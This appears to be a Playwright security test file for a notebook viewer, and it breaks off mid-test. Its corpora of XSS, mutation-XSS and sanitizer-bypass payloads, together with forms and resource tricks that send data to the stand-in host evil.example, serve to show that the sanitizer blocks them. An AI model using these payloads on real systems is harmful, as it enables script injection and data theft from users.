// Regression tests. Run: npm install && npx playwright install chromium && npm test
// (set CHROMIUM_PATH to use an existing Chromium; set BROWSER=firefox or BROWSER=webkit to test another engine). Everything runs offline against a local server.
const fs = require('fs');
const path = require('path');
const { refused, start, stop, open, state, visibleCopy, nb, md, code, hostOf } = require('./harness');
const shots = require('./png');

const H = '#/github/o/r/blob/main/t.ipynb';
const OUT = path.join(__dirname, 'out');
const tests = [];
const test = (name, fn) => tests.push({ name, fn });
const assert = (cond, detail) => { if (!cond) throw new Error(detail === undefined ? 'assertion failed' : typeof detail === 'string' ? detail : JSON.stringify(detail)); };
const good = nb([md('hello')]);
const out = html => code('1', [{ output_type: 'display_data', metadata: {}, data: { 'text/html': html } }]);
// The viewer builds its copy in JavaScript, so the rendered page is the only place those strings can be read. Every
// browser test hands over the text it leaves on screen and the last test below checks the lot, so a message that only
// appears after a click is covered by whichever test made it appear.
const COPY_STRAYS = {
  '"': 'straight double quote',
  "'": 'straight apostrophe',
  '\u00a0': 'non-breaking space',
  '\u202f': 'narrow non-breaking space',
  '\u2009': 'thin space',
  '\u200b': 'zero-width space',
  '\u00ad': 'soft hyphen',
  '\ufeff': 'byte order mark',
};
const copyStrays = [];
let copyPages = 0;
let running = '';
async function readCopy(page) {
  if (page.isClosed()) return;
  const text = await visibleCopy(page);
  if (text.length < 200) return; // a blank or half-rendered page says nothing about the copy
  copyPages += 1;
  for (const [needle, label] of Object.entries(COPY_STRAYS)) {
    for (let at = text.indexOf(needle); at !== -1; at = text.indexOf(needle, at + 1)) {
      copyStrays.push(`${running}: ${label} ...${text.slice(Math.max(0, at - 40), at + 40).replace(/\s+/g, ' ').trim()}...`);
    }
  }
}
const run = async (opts, fn) => { const s = await open(opts); try { const value = await fn(s); await readCopy(s.page); return value; } finally { await s.ctx.close(); } };

// Firefox answers a clipboard read with a Paste prompt nobody can press here, and waits for ever, so the read is bounded.
const readClipboard = page => page.evaluate(() => Promise.race([navigator.clipboard.readText(), new Promise(r => setTimeout(r, 2000, null))])).catch(() => null);

/* ---------- security ---------- */

test('sanitizer: forms and overlays are removed and author CSS stays scoped to its cell', () => run({
  hash: H, settle: 400,
  raw: nb([
    md('<form action="https://evil.example/steal" method="post"><input name="pw" type="password"><button>Sign in</button></form>\n\n<div style="position:fixed;inset:0;z-index:999999;background:#fff">overlay</div>\n\n<p>x</p><style>.bar{display:none!important}</style>'),
    code('1', [{ output_type: 'display_data', metadata: {}, data: { 'text/html': ['<form action="https://evil.example/x"><input type="password"></form><div style="position:fixed;inset:0">o</div><style>.bar{display:none}</style>'] } }]),
  ]),
}, async ({ page }) => {
  const r = await page.evaluate(() => ({
    forms: document.querySelectorAll('.cells form, .cells input, .cells button:not(.btn):not(.cell-link):not(.cell-link)').length,
    unscoped: [...document.querySelectorAll('.cells style')].filter(st => !/^\s*\.nbv-/.test(st.textContent)).length,
    fixed: [...document.querySelectorAll('.cells *')].filter(e => getComputedStyle(e).position === 'fixed').length,
    barVisible: getComputedStyle(document.querySelector('.bar')).display !== 'none',
    topIsApp: !!document.elementFromPoint(50, 20).closest('.bar'),
  }));
  assert(r.forms === 0 && r.unscoped === 0 && r.fixed === 0 && r.barVisible && r.topIsApp, r);
}));

test('xss corpus: nothing executes', () => run({
  hash: H, settle: 500,
  raw: nb([
    md('<img src=x onerror="window.__pwn=1">\n\n<svg onload="window.__pwn=2"></svg>\n\n[a](javascript:window.__pwn=3)\n\n<iframe srcdoc="<script>parent.__pwn=4</script>"></iframe>\n\n<details open ontoggle="window.__pwn=5">x</details>\n\n<math><mtext><table><mglyph><style><img src=x onerror="window.__pwn=6">'),
    code('1', [{ output_type: 'display_data', metadata: {}, data: { 'text/html': ['<script>window.__pwn=7</script><object data="javascript:window.__pwn=8"></object><a href="java&#9;script:window.__pwn=9">x</a>'], 'image/svg+xml': ['<svg onload="window.__pwn=10"/>'] } }]),
  ]),
}, async ({ page }) => {
  assert(await page.evaluate(() => window.__pwn === undefined), 'a payload ran');
  assert(await page.evaluate(() => ![...document.querySelectorAll('.cells a')].some(a => /^\s*javascript:/i.test(a.getAttribute('href') || ''))), 'javascript: link survived');
}));

// Attacks on the cleaning itself: markup that is harmless when it is read once and turns into something else when the
// browser writes it out and reads it again, which is what a saved .html export does.
const BOOM = n => `window.__pwn=(window.__pwn||[]).concat('${n}')`;
const ATTACKS = {
  'math-mglyph': b => `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=x onerror=${b}&gt;">`,
  'math-annotation': b => `<math><annotation-xml encoding="text/html"><style><img src=x onerror="${b}"></style></annotation-xml></math>`,
  'math-in-form': b => `<form><math><mtext></form><form><mglyph><style></math><img src=x onerror="${b}">`,
  'svg-style': b => `<svg><style><img src=x onerror="${b}"></style></svg>`,
  'svg-p-style': b => `<svg></p><style><a id="</style><img src=x onerror=${b}>">`,
  'svg-title-html': b => `<svg><title><style><img src="</style><img src=x onerror='${b}'>"></title></svg>`,
  'svg-foreign': b => `<svg><foreignObject><body onload="${b}"><iframe srcdoc="<script>parent.${b}</script>"></iframe></foreignObject></svg>`,
  'svg-script': b => `<svg><script>${b}</script><script href="data:text/javascript,${b}"/></svg>`,
  'svg-use-data': b => `<svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><image href='1' onerror='${b}'/></svg>#x"/></svg>`,
  'svg-animate-href': b => `<svg><a><animate attributeName="href" values="javascript:${b}"/><text y="20">x</text></a></svg>`,
  'svg-animate-onbegin': b => `<svg><animate onbegin="${b}" attributeName="x" dur="1s"/><set onbegin="${b}" attributeName="x"/></svg>`,
  'noscript': b => `<noscript><p title="</noscript><img src=x onerror=${b}>">`,
  'template': b => `<template><img src=x onerror="${b}"></template>`,
  'template-shadow': b => `<div><template shadowrootmode="open"><img src=x onerror="${b}"></template></div>`,
  'textarea': b => `<textarea><p title="</textarea><img src=x onerror=${b}>"></textarea>`,
  'xmp': b => `<xmp><p title="</xmp><img src=x onerror=${b}>"></xmp>`,
  'noembed': b => `<noembed><p title="</noembed><img src=x onerror=${b}>">`,
  'comment': b => `<!--<img src="--><img src=x onerror=${b}//">`,
  'comment-bang': b => `<!-- --!><img src=x onerror=${b}> -->`,
  'cdata': b => `<svg><![CDATA[</svg><img src=x onerror=${b}>]]></svg>`,
  'nested-forms': b => `<div><form><div></form><form></div><img src=x onerror="${b}"></form></div>`,
  'deep-nesting': b => `${'<div>'.repeat(600)}<table><td><svg><desc><img src=x onerror="${b}">`,
  'css-close-style': b => `<style>.a::before{content:"\\3c /style>\\3c img src=x onerror=${b}>"}</style><p class="a">x</p>`,
  'css-selector-close': b => `<style>[title="\\3c /style>\\3c img src=x onerror=${b}>"]{color:red}</style>x`,
  'css-attr-close': b => `<p style="font-family:'\\3c /style>\\3c img src=x onerror=${b}>'">x</p>`,
  'attr-lt': b => `<a title="<style></style><img src=x onerror=${b}>" id="</title><img src=x onerror=${b}>">x</a>`,
  'clobber': b => `<form id="x"><input name="attributes"><input name="nodeName"><input name="childNodes"></form><a id="DOMPurify"></a><a id="marked" name="parse"></a><img src=x onerror="${b}">`,
  'custom-element': b => `<x-y is="z" onfocus="${b}" autofocus tabindex="1">x</x-y>`,
  'handlers': b => `<details open ontoggle="${b}"><summary>x</summary></details><video onloadstart="${b}"><source onerror="${b}"></video><p onanimationstart="${b}" style="animation:a 1s">x</p>`,
  'iframe-kinds': b => `<iframe src="javascript:parent.${b}"></iframe><object data="data:text/html,x"></object><embed src="javascript:${b}"><frameset onload="${b}">`,
  'script-kinds': b => `<script>${b}</script><SCRIPT SRC="data:text/javascript,${b}"></SCRIPT><scr<script>ipt>${b}</script>`,
  'link-kinds': b => `<a class="boom" href="javascript:${b}">x</a><a class="boom" href="&#1;java&#10;script:${b}">x</a><a class="boom" href="data:text/html,x">x</a><svg><a class="boom" xlink:href="javascript:${b}"><text>x</text></a></svg><map name="m"><area class="boom" href="javascript:${b}"></map>`,
};

test('attack corpus: nothing runs in an output, in markdown, in a widget, or in the exported file', async () => {
  const cells = Object.entries(ATTACKS).flatMap(([name, make]) => [
    code('1', [{ output_type: 'display_data', metadata: {}, data: { 'text/html': make(BOOM('html-' + name)) } }]),
    md(make(BOOM('md-' + name))),
  ]);
  const VIEW = 'application/vnd.jupyter.widget-view+json';
  const state = {};
  Object.entries(ATTACKS).forEach(([name, make], i) => {
    const v = make(BOOM('widget-' + name));
    state['w' + i] = { model_name: i % 2 ? 'HTMLMathModel' : 'HTMLModel', model_module: '@jupyter-widgets/controls', state: { value: v, description: v } };
    cells.push(code('1', [{ output_type: 'display_data', metadata: {}, data: { [VIEW]: { model_id: 'w' + i } } }]));
  });
  // An attachment's type and content are pasted into the markdown, so they are as untrusted as the rest.
  cells.push({ ...md('![x](attachment:a.png)\n\n<img src="attachment:b.png">'), attachments: {
    'a.png': { [`image/png,x" onerror="${BOOM('attachment-type')}`]: 'AAAA' },
    'b.png': { 'image/png': `AAAA" onerror="${BOOM('attachment-data')}` },
  } });
  const notebook = u => ({ body: { nbformat: 4, nbformat_minor: 5, metadata: { kernelspec: { language: 'python', name: 'python3' }, widgets: { 'application/vnd.jupyter.widget-state+json': { state, version_major: 2, version_minor: 0 } } }, cells } });
  await run({ hash: H, settle: 800, raw: notebook }, async ({ page, ctx }) => {
    const probe = p => p.evaluate(() => {
      const root = document.querySelector('.cells');
      for (const a of root.querySelectorAll('.boom')) a.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true }));
      const bad = [];
      for (const el of root.querySelectorAll('*')) {
        if (/^(script|iframe|object|embed|frame|base|meta|link|form|dialog|template)$/i.test(el.tagName)) bad.push(el.tagName);
        for (const a of el.attributes) if (/^on/i.test(a.name) || (/href$/.test(a.name) && /^\s*(?:javascript|data):/i.test(a.value) && !/^image$/i.test(el.tagName))) bad.push(`${el.tagName} ${a.name}`);
      }
      return { ran: window.__pwn || [], bad };
    });
    await page.waitForFunction(n => document.querySelectorAll('.cells > .cell').length === n, cells.length, { timeout: 20000 });
    await page.waitForTimeout(300); // time for anything that slipped through to run
    const s = await probe(page);
    assert(!s.ran.length && !s.bad.length, s);
    // The export goes through text and back. Its own policy blocks scripts, so it is removed: the content has to be clean by itself.
    await page.click('#export-menu summary');
    const [dl] = await Promise.all([page.waitForEvent('download'), page.click('#export-menu [data-export="html"]')]);
    const text = fs.readFileSync(await dl.path(), 'utf8');
    const bare = text.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, '');
    assert(bare !== text, 'the export has no policy to remove');
    const saved = await ctx.newPage();
    await saved.route('**/*', r => (/bare\.html$/.test(r.request().url()) ? r.fulfill({ contentType: 'text/html; charset=utf-8', body: bare }) : r.fulfill({ status: 404, body: '' })));
    await saved.goto('https://saved.example/bare.html');
    await saved.waitForTimeout(400);
    const e = await probe(saved);
    assert(!e.ran.length && !e.bad.length, { exported: e });
    await page.close(); // the payloads shown as text are not site copy
  });
});

test('a notebook cannot use the page\'s own ids, classes or state', () => run({
  hash: H, settle: 500, api: () => ({ body: [] }),
  raw: nb([
    out('<div id="cells">a</div><p id="settings" class="btn primary findbar error-box cell">b</p><details class="menu ref-menu" open><div class="ref-list"></div></details><dialog open>c</dialog>'),
    out('<i class="plotly-frame">x</i>'.repeat(9) + '<p data-export="html" data-jump-cell="1" data-nbv-src="x" tabindex="3" popover>d</p><style>.btn{color:rgb(1, 2, 3)} .mine{color:rgb(4, 5, 6)}</style><b class="btn">e</b><i class="mine">f</i>'),
  ]),
}, async ({ page, requests, errors }) => {
  const s = await page.evaluate(() => {
    const cells = document.querySelector('.cells');
    return {
      ids: ['cells', 'settings'].map(i => document.querySelectorAll(`[id="${i}"]`).length),
      classes: ['btn.primary', 'findbar', 'error-box', 'menu', 'plotly-frame', 'cell .cell'].filter(c => cells.querySelector('.' + c)),
      attrs: [...cells.querySelectorAll('.html-out *')].flatMap(e => e.getAttributeNames()).filter(n => /^data-|tabindex|popover/.test(n)),
      dialog: Boolean(cells.querySelector('dialog')),
      colors: ['b', 'i:last-child'].map(q => getComputedStyle([...document.querySelectorAll('.html-out')][1].querySelector(q)).color),
    };
  });
  assert(s.ids.join() === '1,1' && !s.classes.length && !s.attrs.length && !s.dialog, s);
  assert(s.colors.join() === 'rgb(1, 2, 3),rgb(4, 5, 6)', 'the notebook lost its own styles: ' + s.colors);
  assert(requests.every(u => hostOf(u) === 'raw.githubusercontent.com'), requests);
  await page.keyboard.press('Escape');
  await page.keyboard.press('?');
  assert(await page.evaluate(() => document.getElementById('shortcuts-dialog').open), 'the keyboard shortcuts stopped working');
  assert(!errors.length, errors);
}));

test('ids still work inside a notebook: links, tables, labels, SVG and Styler colours', () => run({
  hash: H, settle: 400,
  raw: nb([
    md('[one](#sec-one) [two](#Second-Heading) [three](#links) [four](#settings) [home](#/)\n\n<a name="sec-one"></a>\n\n' + 'filler\n\n'.repeat(60)),
    md('## Second Heading\n\n' + 'filler\n\n'.repeat(60) + '<h3 id="links">Three</h3>\n\n' + 'filler\n\n'.repeat(60)),
    out('<style>#T_ab_row0_col0, [id="T_cd"] { color: rgb(9, 8, 7) } #T_ab .col\\.x:not(#other) { color: rgb(7, 8, 9) } td[title="#no .btn"] { color: rgb(5, 5, 5) }</style><table id="T_ab" aria-describedby="cap note"><caption id="cap">c</caption><tr><td id="T_ab_row0_col0">1</td><td id="T_cd">2</td><td class="col.x">3</td><td title="#no .btn">4</td></tr></table><p id="note">n</p><p><a href="#links">inside</a> <a href="https://example.org/">away</a></p>'),
    out('<svg width="40" height="20"><defs><linearGradient id="g"><stop stop-color="red"/></linearGradient></defs><rect width="9" height="9" fill="url(#g)"/></svg>'),
  ]),
}, async ({ page }) => {
  const s = await page.evaluate(() => {
    const at = q => document.querySelector('.cells ' + q);
    const has = v => Boolean(document.getElementById(v));
    const t = at('table');
    return {
      colors: [...t.querySelectorAll('td')].map(c => getComputedStyle(c).color),
      caption: t.getAttribute('aria-describedby').split(' ').every(has),
      fill: has(/#([^)"']+)/.exec(at('svg > rect').getAttribute('fill'))[1]),
      home: [...document.querySelectorAll('.cells a')].find(a => a.textContent === 'home').getAttribute('href'),
      away: [...document.querySelectorAll('.html-out a')].map(a => a.target),
    };
  });
  assert(s.colors.join('|') === 'rgb(9, 8, 7)|rgb(9, 8, 7)|rgb(7, 8, 9)|rgb(5, 5, 5)', s.colors);
  assert(s.caption && s.fill && s.home === '#/', s);
  assert(s.away.join() === ',_blank', 'a link inside the output left the page: ' + s.away);
  await page.emulateMedia({ reducedMotion: 'reduce' }); // a jump lands at once, so the next one cannot overlap it
  const jump = async (label, target) => {
    await page.evaluate(() => window.scrollTo(0, 0));
    await page.evaluate(x => [...document.querySelectorAll('.cells a')].find(a => a.textContent === x).click(), label);
    if (!target) { await page.waitForTimeout(400); return page.evaluate(() => window.scrollY); }
    await page.waitForFunction(q => { const r = [...document.querySelectorAll('.cells ' + q)].pop().getBoundingClientRect(); return r.top > -5 && r.top < 200; }, target, { timeout: 5000 });
    return 0;
  };
  await jump('two', 'h2');
  await jump('three', 'h3');
  await jump('inside', 'h3');
  assert(await jump('four') === 0, 'a link reached the page\'s own dialog');
  assert(await page.evaluate(() => location.hash) === H, 'a link inside the notebook changed the address');
}));

test('markdown: an unclosed link or font stays in its own cell', () => run({
  hash: H, settle: 400, raw: nb([md('one'), md('<font color="red">two <a href="https://evil.example/">x'), md('three'), md('four <b>five</b>')]),
}, async ({ page }) => {
  const n = await page.evaluate(() => [...document.querySelectorAll('.cell')].map(c => c.querySelectorAll('font, .prose a').length));
  assert(n[1] > 0 && !n[0] && !n[2] && !n[3], n);
}));

test('the chart frame cannot sign the reader in or steer the page', () => run({
  hash: H, settle: 300, serviceWorkers: 'block',
  raw: nb([code('1', [{ output_type: 'display_data', metadata: {}, data: { 'application/vnd.plotly.v1+json': { data: [{ y: [1, 2] }], layout: {} } } }])]),
}, async ({ page }) => {
  await page.click('.plotly-run');
  await page.waitForFunction(() => /running/.test(document.querySelector('.plotly-ui .note').textContent), null, { timeout: 20000 });
  const frame = page.frames().find(f => /sandbox\/plotly/.test(f.url()));
  await frame.evaluate(() => {
    for (const m of [{ type: 'nbv-token', token: 'ghu_planted' }, { type: 'nbv-signin-error', error: 'Paste your password' }, 'x', null, { type: 'error' }]) window.parent.postMessage(m, '*');
  });
  await page.waitForFunction(() => !document.querySelector('.plotly-frame'), null, { timeout: 5000 }); // the last message, its own failure, is the one it may send
  const s = await page.evaluate(() => ({ token: localStorage.getItem('nbv.token'), dialog: document.getElementById('settings').open }));
  assert(s.token === null && !s.dialog, s);
}));

test('the page only accepts HTML and scripts from its own two doors', async () => {
  const src = fs.readFileSync(path.join(__dirname, '..', 'assets', 'js', 'app.js'), 'utf8');
  const writes = src.match(/\.(?:innerHTML|outerHTML|srcdoc)\s*\+?=[^=].*|insertAdjacentHTML|document\.write|createContextualFragment|parseFromString/g) || [];
  assert(writes.length === 2 && writes.every(w => w.includes('trusted.createHTML(')), 'HTML is written outside setHtml and setTokens: ' + writes.join(' | '));
  const before = refused.length;
  await run({ hash: H, raw: good, settle: 200 }, async ({ page }) => {
    const s = await page.evaluate(() => {
      if (!window.trustedTypes) return null;
      const refuses = fn => { try { fn(); return false; } catch { return true; } };
      return {
        html: refuses(() => { document.createElement('div').innerHTML = '<b>x</b>'; }),
        script: refuses(() => { document.createElement('script').src = '/assets/js/app.js'; }),
        worker: refuses(() => { trustedTypes.createPolicy('nbview', { createHTML: x => x }); }),
        policy: refuses(() => { trustedTypes.createPolicy('mine', { createHTML: x => x }); }),
        fallback: refuses(() => { trustedTypes.createPolicy('default', { createHTML: x => x }); }),
      };
    });
    assert(s === null || Object.values(s).every(Boolean), s);
    assert(s !== null || process.env.BROWSER === 'firefox', 'this browser has no Trusted Types, so nothing was checked');
    await page.waitForTimeout(100);
  });
  refused.length = before; // asked for above
});

test('a name the page forgot to escape still cannot run anything', () => run({ hash: '', settle: 200 }, async ({ ctx }) => {
  const src = fs.readFileSync(path.join(__dirname, '..', 'assets', 'js', 'app.js'), 'utf8');
  const helper = src.slice(src.indexOf('  const LIBRARY = '), src.indexOf('  const enc = '));
  assert(/function setHtml/.test(helper) && /function setTokens/.test(helper), 'the helpers moved');
  const page = await ctx.newPage(); // a blank page: no policy, so only the helper stands in the way
  const s = await page.evaluate(async code => {
    const { setHtml, setTokens, trusted } = new Function(`${code}; return { setHtml, setTokens, trusted };`)();
    const bad = '<img src=x onerror="window.__pwn=1"><script>window.__pwn=2</scr' + 'ipt><iframe srcdoc="<script>parent.__pwn=3</scr' + 'ipt>"></iframe><a href=" java\nscript:window.__pwn=4">x</a><svg onload="window.__pwn=5"></svg><style>*{color:red}</style><a href="/ok" class="btn">fine</a>';
    const res = {};
    for (const [k, fn] of [['html', setHtml], ['tokens', setTokens]]) {
      const el = document.body.appendChild(document.createElement('div'));
      fn(el, bad);
      for (const a of el.querySelectorAll('a')) if (!a.getAttribute('href')) a.click();
      res[k] = el.innerHTML;
    }
    const code2 = document.createElement('pre');
    setTokens(code2, '<span class="k">def</span> f &lt;b&gt;');
    res.code = code2.innerHTML;
    res.libs = ['assets/vendor/katex/katex.min.js', 'https://evil.example/x.js', '//evil.example/x.js', 'assets/vendor/../../x.js', 'data:text/javascript,1'].map(u => { try { trusted.createScriptURL(u); return true; } catch { return false; } });
    await new Promise(r => setTimeout(r, 200));
    res.ran = window.__pwn;
    res.typed = Boolean(window.trustedTypes);
    return res;
  }, helper);
  assert(s.ran === undefined, 'ran: ' + s.ran);
  for (const k of ['html', 'tokens']) assert(!/onerror|onload|<script|<iframe|<style|javascript|java\n/.test(s[k]) && /<a href="\/ok" class="btn">fine<\/a>/.test(s[k]), s[k]);
  assert(s.code === '<span class="k">def</span> f &lt;b&gt;', s.code);
  assert(!s.typed || s.libs.join() === 'true,false,false,false,false', s.libs);
}));

// Every way HTML, SVG or CSS can name a file the browser fetches by itself. Each address carries its own name, so a
// request says which one got through.
const OUTSIDE = 'https://evil.example/';
const PIXEL = 'data:image/gif;base64,R0lGODlhAQABAAAAACw=';
const FETCHES = {
  'img-src': u => `<img src="${u}">`,
  'img-no-scheme': u => `<img src="${u.slice(6)}">`,
  'img-backslash': u => `<img src="/\\${u.slice(8)}">`,
  'img-newline': u => `<img src="ht&#10;tps://${u.slice(8)}">`,
  'img-srcset': u => `<img srcset="${u} 1x">`,
  'img-src-and-srcset': u => `<img src="https://raw.githubusercontent.com/o/r/main/ok.png" srcset="${u} 1x">`,
  'picture': u => `<picture><source srcset="${u}"><img src="${PIXEL}"></picture>`,
  'video-src': u => `<video src="${u}" autoplay muted></video>`,
  'video-poster': u => `<video poster="${u}" controls></video>`,
  'video-source': u => `<video autoplay muted><source src="${u}"></video>`,
  'video-track': u => `<video controls src="data:video/mp4;base64,AAAA"><track default src="${u}"></video>`,
  'audio-src': u => `<audio src="${u}" controls></audio>`,
  'svg-image': u => `<svg width="20" height="20"><image href="${u}" width="20" height="20"/></svg>`,
  'svg-image-xlink': u => `<svg width="20" height="20"><image xlink:href="${u}" width="20" height="20"/></svg>`,
  'svg-image-animated': u => `<svg width="20" height="20"><image href="${PIXEL}" width="20" height="20"><animate attributeName="href" to="${u}" dur="1ms" fill="freeze"/><set attributeName="href" to="${u}"/></image></svg>`,
  'svg-feimage': u => `<svg width="20" height="20"><filter id="fe"><feImage href="${u}"/></filter><rect width="20" height="20" filter="url(#fe)"/></svg>`,
  'svg-use': u => `<svg width="20" height="20"><use href="${u}#x"/></svg>`,
  'svg-fill': u => `<svg width="20" height="20"><rect width="20" height="20" fill="url(${u}#x)"/></svg>`,
  'svg-fill-escaped': u => `<svg width="20" height="20"><rect width="20" height="20" fill="u\\72l(${u}#x)"/></svg>`,
  'svg-mask': u => `<svg width="20" height="20"><rect width="20" height="20" mask="url('${u}#x')"/></svg>`,
  'svg-filter': u => `<svg width="20" height="20"><rect width="20" height="20" filter="url( ${u}#x )"/></svg>`,
  'table-background': u => `<table background="${u}"><tr><td>x</td></tr></table>`,
  'td-background': u => `<table><tr><td background="${u}">x</td></tr></table>`,
  'style-url': u => `<div style="background:url(${u})">x</div>`,
  'style-variable': u => `<div style="--x:url(${u});background:var(--x)">x</div>`,
  'style-variable-escaped': u => `<div style="--x:u\\72l(${u});background:var(--x)">x</div>`,
  'style-fallback': u => `<div style="background:var(--none, url(${u}))">x</div>`,
  'style-fallback-escaped': u => `<div style="background-image:var(--none, \\75 rl(${u}))">x</div>`,
  'style-image-set': u => `<p style="background-image:-webkit-image-set('${u}' 1x)">x</p>`,
  'style-list': u => `<ul style="list-style-image:url(${u})"><li>x</li></ul>`,
  'sheet-escaped': u => `<style>p{background:\\75rl(${u})}</style><p>x</p>`,
  'sheet-fallback': u => `<style>p{background:var(--none, url(${u}))}</style><p>x</p>`,
  'sheet-content': u => `<style>p::before{content:url(${u})}</style><p>x</p>`,
  'sheet-import': u => `<style>@import "${u}";@font-face{font-family:zz;src:url(${u})}p{font-family:zz}</style><p>x</p>`,
};
const fetchPayloads = where => Object.entries(FETCHES).map(([name, build]) => build(`${OUTSIDE}${where}-${name}`));
const leaked = requests => [...new Set(requests.filter(u => hostOf(u) === 'evil.example').map(u => u.replace(OUTSIDE, '')))];
// A cell far below the fold is not painted, and an unpainted background is not fetched, so the page is tall enough for all.
const TALL = { width: 1100, height: 12000 };

test('opening a notebook makes no request to another host, however the file is named', () => run({
  serviceWorkers: 'block', hash: H, settle: 900, viewport: TALL,
  raw: u => (/\.ipynb/.test(u) ? { body: nb([
    ...fetchPayloads('md').map(p => md(`text\n\n${p}\n`)),
    ...fetchPayloads('html').map(p => code('1', [{ output_type: 'display_data', metadata: {}, data: { 'text/html': [p] } }])),
  ]) } : { body: '', type: 'image/png' }),
}, async ({ page, requests }) => {
  const s = await state(page);
  const failed = await page.evaluate(() => document.querySelectorAll('.cell-failed, .cell-error').length);
  assert(s.cells === Object.keys(FETCHES).length * 2 && failed === 0, { ...s, failed }); // a cell that did not render proves nothing
  assert(!leaked(requests).length, leaked(requests));
}));

test('a folder README and a saved widget make no request to another host either', async () => {
  await run({
    serviceWorkers: 'block', hash: '#/github/o/r/tree/main', settle: 900, viewport: TALL,
    api: [{ type: 'file', name: 'README.md', path: 'README.md', size: 10, download_url: 'https://raw.githubusercontent.com/o/r/main/README.md' }],
    raw: u => (/README/.test(u) ? { body: fetchPayloads('readme').map(p => `text\n\n${p}\n`).join('\n'), type: 'text/plain' } : { body: '', type: 'image/png' }),
  }, async ({ page, requests }) => {
    assert(await page.evaluate(() => document.querySelectorAll('#readme .img-blocked').length > 3), 'the README did not render');
    assert(!leaked(requests).length, leaked(requests));
  });
  const st = { w: { model_name: 'HTMLModel', state: { value: fetchPayloads('widget').join('\n') } } };
  await run({
    serviceWorkers: 'block', hash: H, settle: 900, viewport: TALL,
    raw: u => (/\.ipynb/.test(u) ? { body: nb([code('w', [{ output_type: 'display_data', metadata: {}, data: { 'application/vnd.jupyter.widget-view+json': { model_id: 'w', version_major: 2, version_minor: 0 } } }])],
      { widgets: { 'application/vnd.jupyter.widget-state+json': { state: st, version_major: 2, version_minor: 0 } } }) } : { body: '', type: 'image/png' }),
  }, async ({ page, requests }) => {
    // The image is offered behind a click here as it is everywhere else, not dropped without a word.
    assert(await page.evaluate(() => document.querySelectorAll('.widget-html .img-blocked').length > 0), 'a blocked image in a widget is not offered');
    assert(!leaked(requests).length, leaked(requests));
  });
});

test('blocked media names its host and loads nothing until asked', () => run({
  serviceWorkers: 'block', hash: H, settle: 500,
  raw: nb([md(`<img src="//evil.example/a.png" alt="chart">\n\n<video controls><source src="${OUTSIDE}b.mp4"></video>\n\n<audio controls src="${OUTSIDE}c.mp3"></audio>`)]),
  other: () => ({ body: '', type: 'image/png' }),
}, async ({ page, requests }) => {
  const r = await page.evaluate(() => [...document.querySelectorAll('.cells .img-blocked')].map(e => ({ tag: e.tagName, text: e.textContent, href: e.getAttribute('href'), referrer: e.getAttribute('referrerpolicy'), target: e.getAttribute('target') })));
  assert(r.length === 3 && !leaked(requests).length, { r, requests });
  assert(r[0].tag === 'BUTTON' && r[0].text.startsWith('Image from evil.example'), r);
  assert(r[1].text === 'Video from evil.example Open' && r[2].text === 'Audio from evil.example Open', r);
  assert(r[1].href === OUTSIDE + 'b.mp4' && r[1].referrer === 'no-referrer' && r[1].target === '_blank', r);
  await page.click('.cells button.img-blocked');
  for (let i = 0; i < 40 && !leaked(requests).length; i++) await page.waitForTimeout(50);
  assert(leaked(requests).join() === 'a.png', leaked(requests));
}));

test('a relative image or video is read from the repo, and never asked of this site', async () => {
  const cells = [
    md('![one](img/plot-md.png)\n\n<video controls src="img/plot-md.mp4"></video>'),
    code('1', [{ output_type: 'display_data', metadata: {}, data: { 'text/html': ['<img src="img/plot-html.png"><audio controls><source src="img/plot-html.mp3"></audio>'] } }]),
  ];
  const watch = page => { const own = []; page.on('request', r => { if (/plot-/.test(r.url())) own.push(r.url()); }); return own; };
  await run({
    serviceWorkers: 'block', hash: '', settle: 200,
    raw: u => (/\.ipynb/.test(u) ? { body: nb(cells) } : { body: '', type: 'image/png' }),
  }, async ({ page, base }) => {
    const seen = watch(page);
    await page.evaluate(h => { location.hash = h; }, '#/github/o/r/blob/main/dir/t.ipynb');
    await page.waitForSelector('.cells video');
    await page.waitForTimeout(500);
    const srcs = await page.evaluate(() => [...document.querySelectorAll('.cells [src]')].map(e => e.getAttribute('src')));
    assert(srcs.length === 4 && srcs.every(s => s.startsWith('https://raw.githubusercontent.com/o/r/main/dir/img/plot-')), srcs);
    assert(!seen.some(u => u.startsWith(base)), seen);
  });
  // A file from disk has no repo to read from, so the picture stays missing and its name stays here.
  await run({ serviceWorkers: 'block', hash: '', settle: 200 }, async ({ page }) => {
    const seen = watch(page);
    await page.setInputFiles('input[type="file"]', { name: 'local.ipynb', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(nb(cells))) });
    await page.waitForSelector('.cells .cell');
    await page.waitForTimeout(500);
    assert(!seen.length, seen);
  });
});

test('the request guard leaves ordinary notebook content alone', () => run({
  serviceWorkers: 'block', hash: H, settle: 500,
  raw: u => (/\.ipynb/.test(u) ? { body: nb([
    md('![rel](img/plot.png)\n\n<img id="abs" src="https://user-images.githubusercontent.com/1/x.png">\n\n<video controls src="https://user-images.githubusercontent.com/1/x.mp4"></video>\n\n[link](https://example.com/page)'),
    code('1', [{ output_type: 'display_data', metadata: {}, data: { 'text/html': [
      '<svg id="pic" width="40" height="40" viewBox="0 0 40 40"><defs><linearGradient id="g0"><stop offset="0" stop-color="red"/></linearGradient><linearGradient id="g1" xlink:href="#g0"/><clipPath id="c1"><rect width="40" height="40"/></clipPath></defs><a xlink:href="https://example.com/svg"><rect width="40" height="40" fill="url(#g1)" clip-path="url(\'#c1\')"/></a></svg>' +
      '<style>td{color:rgb(1, 2, 3)}</style><table style="--w:2px;border:var(--w) solid red"><tr><td>x</td></tr></table>',
    ] } }]),
  ]) } : { body: '', type: 'image/png' }),
  other: () => ({ body: '', type: 'image/png' }),
}, async ({ page, requests }) => {
  const r = await page.evaluate(() => {
    const byId = id => document.getElementById('user-content-' + id);
    const rect = byId('pic').querySelector('a rect');
    return {
      rel: document.querySelector('.cells img[alt="rel"]').src, abs: byId('abs').src,
      video: document.querySelector('.cells video').getAttribute('src'), blocked: document.querySelectorAll('.cells .img-blocked').length,
      fill: rect.getAttribute('fill'), clip: rect.getAttribute('clip-path'), grad: byId('g1').getAttribute('xlink:href'),
      svgLink: byId('pic').querySelector('a').getAttribute('xlink:href'), link: document.querySelector('.cells .prose a').getAttribute('href'),
      td: getComputedStyle(document.querySelector('.html-out td')).color, border: getComputedStyle(document.querySelector('.html-out table')).borderTopWidth,
    };
  });
